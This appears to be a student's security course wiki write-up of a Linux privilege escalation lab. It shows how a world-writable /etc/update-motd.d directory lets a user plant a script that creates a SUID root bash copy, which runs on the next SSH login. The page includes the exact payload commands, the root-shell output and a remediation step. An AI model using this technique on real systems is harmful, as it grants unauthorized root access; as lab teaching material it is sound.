## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery 
<img width="687" height="171" alt="image" src="https://github.com/user-attachments/assets/2180c627-d6b8-4831-9c3e-377e24ea38dd" />

```
ls -ld /etc/update-motd.d/        # drwxrwxrwx
drwxrwxrwx 2 root root 4096 Mar  5 09:12 /etc/update-motd.d

ls -la /etc/update-motd.d/
-rwxr-xr-x 1 root root 1220 Mar  5 09:12 00-header
-rwxr-xr-x 1 root root 1229 Mar  5 09:12 10-help-text
-rwxr-xr-x 1 root root  299 Mar  5 09:12 90-updates-available
```
<img width="971" height="381" alt="image" src="https://github.com/user-attachments/assets/ed1d6aa0-2d48-4167-8ecc-39f04158d8aa" />


| Commands | Output |
| - | - |
| `ls -ld /etc/update-motd.d/` | the directory's own attributes: drwxrwxrwx = anyone may create files here. |
| `ls -la /etc/update-motd.d/` | the scripts pam_motd runs, in name order. Numbers in the names (00-, 10-, 90-) control the run order - a 99- name runs last. |

# Exploitation
<img width="686" height="171" alt="image" src="https://github.com/user-attachments/assets/073baa64-a7db-4e28-ac87-bb28d49ed5db" />

## Step 1 - drop the script into the MOTD directory. The heredoc creates 99-lab-pwn with the standard single-shot payload:

```
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
```
<img width="494" height="145" alt="image" src="https://github.com/user-attachments/assets/d0c8e666-1c4e-4ff4-b461-788381aaa05e" />

| Command | Output | 
| - | - | 
| `99-` | name prefix so the script runs after the stock ones. | 
| `chmod +x` | pam_motd only runs executable files, so the new file needs its execute bit. | 

* Line 2 - the payload: 
   * copy bash to /tmp/rootshell, set SUID, exit. Single-shot and bounded, per the Safety rules.

## Step 2 - trigger: 
* the next SSH login. Log in again (use the port for your container; ws-01 is port 10001):
```
ssh -p 10001 bthomas@192.168.3.205   # re-login → /tmp/rootshell -p
ls -la /tmp/rootshell
/tmp/rootshell -p
id    # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```
<img width="673" height="153" alt="image" src="https://github.com/user-attachments/assets/b6a18624-f2ea-49b6-8d51-735acb126e30" />

| Command | Output | 
| - | - | 
| `ssh -p 10001 bthomas@192.168.3.205` | a fresh login. As soon as the session is set up, pam_motd runs the scripts in /etc/update-motd.d/ - yours included, as root. |
| `ls -la /tmp/rootshell` | the payload's evidence: a root-owned -rwsr-xr-x file appeared without you running anything privileged. |

## Proof
* ls -la /tmp/rootshell shows the file owned by root with the SUID s, and /tmp/rootshell -p gives a shell where id prints uid=0(root). The fire-and-forget variant id > /tmp/pwned_6 leaves a root-owned proof file instead.

<img width="692" height="147" alt="image" src="https://github.com/user-attachments/assets/f7f6f232-f611-472c-8001-8ceb40ff733c" />

***

<img width="693" height="259" alt="image" src="https://github.com/user-attachments/assets/39ee02f5-b02b-4b49-932a-883051cd1652" />

## Remediation
* /etc/update-motd.d must be root:root 0755 - writable by root only. Anything else turns every login into a root execution event for all users.

